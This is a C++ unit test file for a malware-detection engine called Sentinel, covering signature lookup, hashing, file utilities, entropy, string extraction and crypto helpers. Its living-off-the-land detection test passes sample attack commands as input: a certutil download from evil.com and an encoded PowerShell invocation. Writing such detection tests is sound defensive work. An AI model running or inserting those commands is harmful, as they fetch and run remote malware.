#include <gtest/gtest.h>
#include "SignatureScanner.h"
#include "HashCalculator.h"
#include "ThreatDetector.h"
#include "FileUtils.h"
#include "Logger.h"

using namespace Sentinel;

class SignatureScannerTest : public ::testing::Test {
protected:
    void SetUp() override {
        Logger::Instance().Initialize("test_logs");
        SignatureScanner::Instance().ClearSignatures();
    }

    void TearDown() override {
        SignatureScanner::Instance().ClearSignatures();
    }
};

TEST_F(SignatureScannerTest, AddAndRetrieveSignature) {
    SignatureEntry entry{};
    entry.name = "Test.Malware";
    entry.description = "Test malware signature";
    entry.type = ThreatType::Trojan;
    entry.severity = ThreatSeverity::High;
    entry.hashMd5 = "d41d8cd98f00b204e9800998ecf8427e";
    entry.hashSha1 = "da39a3ee5e6b4b0d3255bfef95601890afd80709";
    entry.hashSha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";
    entry.family = "TestFamily";
    entry.detectionMethod = "Hash";
    entry.active = true;

    SignatureScanner::Instance().AddSignature(entry);
    EXPECT_EQ(SignatureScanner::Instance().GetSignatureCount(), 1);
    EXPECT_TRUE(SignatureScanner::Instance().IsKnownMalware(entry.hashSha256));
    EXPECT_TRUE(SignatureScanner::Instance().IsKnownMalware(entry.hashMd5, entry.hashSha1));
}

TEST_F(SignatureScannerTest, QuerySignaturesByType) {
    SignatureEntry entry1{};
    entry1.name = "Trojan.Test";
    entry1.type = ThreatType::Trojan;
    entry1.severity = ThreatSeverity::High;
    entry1.active = true;
    SignatureScanner::Instance().AddSignature(entry1);

    SignatureEntry entry2{};
    entry2.name = "RAT.Test";
    entry2.type = ThreatType::RAT;
    entry2.severity = ThreatSeverity::Critical;
    entry2.active = true;
    SignatureScanner::Instance().AddSignature(entry2);

    auto trojans = SignatureScanner::Instance().QuerySignatures(ThreatType::Trojan);
    EXPECT_EQ(trojans.size(), 1);
    EXPECT_EQ(trojans[0].name, "Trojan.Test");

    auto highThreats = SignatureScanner::Instance().QuerySignatures(ThreatType::Unknown, ThreatSeverity::High);
    EXPECT_EQ(highThreats.size(), 2);
}

TEST_F(SignatureScannerTest, RemoveSignature) {
    SignatureEntry entry{};
    entry.name = "Test.Malware";
    entry.type = ThreatType::Trojan;
    entry.severity = ThreatSeverity::Medium;
    entry.active = true;
    SignatureScanner::Instance().AddSignature(entry);

    EXPECT_EQ(SignatureScanner::Instance().GetSignatureCount(), 1);
    SignatureScanner::Instance().RemoveSignature(1);
    EXPECT_EQ(SignatureScanner::Instance().GetActiveSignatureCount(), 0);
}

class HashCalculatorTest : public ::testing::Test {
protected:
    void SetUp() override {
        Logger::Instance().Initialize("test_logs");
    }
};

TEST_F(HashCalculatorTest, CalculateBufferMD5) {
    const char* data = "Hello, SENTINEL AI!";
    std::string hash = HashCalculator::Instance().CalculateBufferMD5(
        reinterpret_cast<const uint8_t*>(data), strlen(data));
    EXPECT_FALSE(hash.empty());
    EXPECT_EQ(hash.length(), 32);
}

TEST_F(HashCalculatorTest, CalculateBufferSHA256) {
    const char* data = "Hello, SENTINEL AI!";
    std::string hash = HashCalculator::Instance().CalculateBufferSHA256(
        reinterpret_cast<const uint8_t*>(data), strlen(data));
    EXPECT_FALSE(hash.empty());
    EXPECT_EQ(hash.length(), 64);
}

class FileUtilsTest : public ::testing::Test {
protected:
    void SetUp() override {
        Logger::Instance().Initialize("test_logs");
    }
};

TEST_F(FileUtilsTest, FileExists) {
    EXPECT_TRUE(FileUtils::Instance().FileExists("Core/utils/FileUtils.h"));
    EXPECT_FALSE(FileUtils::Instance().FileExists("nonexistent_file.txt"));
}

TEST_F(FileUtilsTest, GetFileExtension) {
    EXPECT_EQ(FileUtils::Instance().GetFileExtension("test.txt"), ".txt");
    EXPECT_EQ(FileUtils::Instance().GetFileExtension("test.exe"), ".exe");
    EXPECT_EQ(FileUtils::Instance().GetFileExtension("test"), "");
}

TEST_F(FileUtilsTest, IsExecutable) {
    EXPECT_TRUE(FileUtils::Instance().IsExecutable(".exe"));
    EXPECT_TRUE(FileUtils::Instance().IsExecutable(".dll"));
    EXPECT_TRUE(FileUtils::Instance().IsExecutable(".ps1"));
    EXPECT_FALSE(FileUtils::Instance().IsExecutable(".txt"));
    EXPECT_FALSE(FileUtils::Instance().IsExecutable(".jpg"));
}

TEST_F(FileUtilsTest, ExpandEnvironmentVariables) {
    std::string result = FileUtils::Instance().ExpandEnvironmentVariables("%TEMP%");
    EXPECT_FALSE(result.empty());
    EXPECT_NE(result, "%TEMP%");
}

class ThreatDetectorTest : public ::testing::Test {
protected:
    void SetUp() override {
        Logger::Instance().Initialize("test_logs");
        ThreatDetector::Instance().Initialize();
    }
};

TEST_F(ThreatDetectorTest, CalculateEntropy) {
    const char* lowEntropy = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    double entropy = ThreatDetector::Instance().CalculateEntropy(
        reinterpret_cast<const uint8_t*>(lowEntropy), strlen(lowEntropy));
    EXPECT_LT(entropy, 1.0);

    std::vector<uint8_t> highEntropy(256);
    for (int i = 0; i < 256; ++i) {
        highEntropy[i] = static_cast<uint8_t>(i);
    }
    entropy = ThreatDetector::Instance().CalculateEntropy(highEntropy.data(), highEntropy.size());
    EXPECT_GT(entropy, 7.5);
}

TEST_F(ThreatDetectorTest, IsLOLBin) {
    EXPECT_TRUE(ThreatDetector::Instance().IsLOLBin("powershell.exe", "-enc base64payload"));
    EXPECT_TRUE(ThreatDetector::Instance().IsLOLBin("certutil.exe", "-urlcache -f http://evil.com/malware.exe"));
    EXPECT_FALSE(ThreatDetector::Instance().IsLOLBin("notepad.exe", "test.txt"));
}

TEST_F(ThreatDetectorTest, ExtractStrings) {
    const uint8_t data[] = {'H', 'e', 'l', 'l', 'o', 0, 'W', 'o', 'r', 'l', 'd'};
    auto strings = ThreatDetector::Instance().ExtractStrings(data, sizeof(data), 4);
    ASSERT_EQ(strings.size(), 2);
    EXPECT_EQ(strings[0], "Hello");
    EXPECT_EQ(strings[1], "World");
}

class CryptoUtilsTest : public ::testing::Test {
protected:
    void SetUp() override {
        Logger::Instance().Initialize("test_logs");
    }
};

TEST_F(CryptoUtilsTest, GenerateRandomBytes) {
    auto bytes1 = CryptoUtils::Instance().GenerateRandomBytes(32);
    auto bytes2 = CryptoUtils::Instance().GenerateRandomBytes(32);
    EXPECT_EQ(bytes1.size(), 32);
    EXPECT_NE(bytes1, bytes2);
}

TEST_F(CryptoUtilsTest, Base64EncodeDecode) {
    const uint8_t data[] = {0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07};
    std::string encoded = CryptoUtils::Instance().Base64Encode(data, sizeof(data));
    auto decoded = CryptoUtils::Instance().Base64Decode(encoded);
    EXPECT_EQ(decoded.size(), sizeof(data));
    EXPECT_EQ(memcmp(decoded.data(), data, sizeof(data)), 0);
}

TEST_F(CryptoUtilsTest, XorEncryptDecrypt) {
    std::string data = "Secret SENTINEL AI data";
    std::string key = "encryption_key";
    std::string encrypted = CryptoUtils::Instance().XorEncrypt(data, key);
    std::string decrypted = CryptoUtils::Instance().XorDecrypt(encrypted, key);
    EXPECT_EQ(data, decrypted);
}

int main(int argc, char** argv) {
    ::testing::InitGoogleTest(&argc, argv);
    return RUN_ALL_TESTS();
}
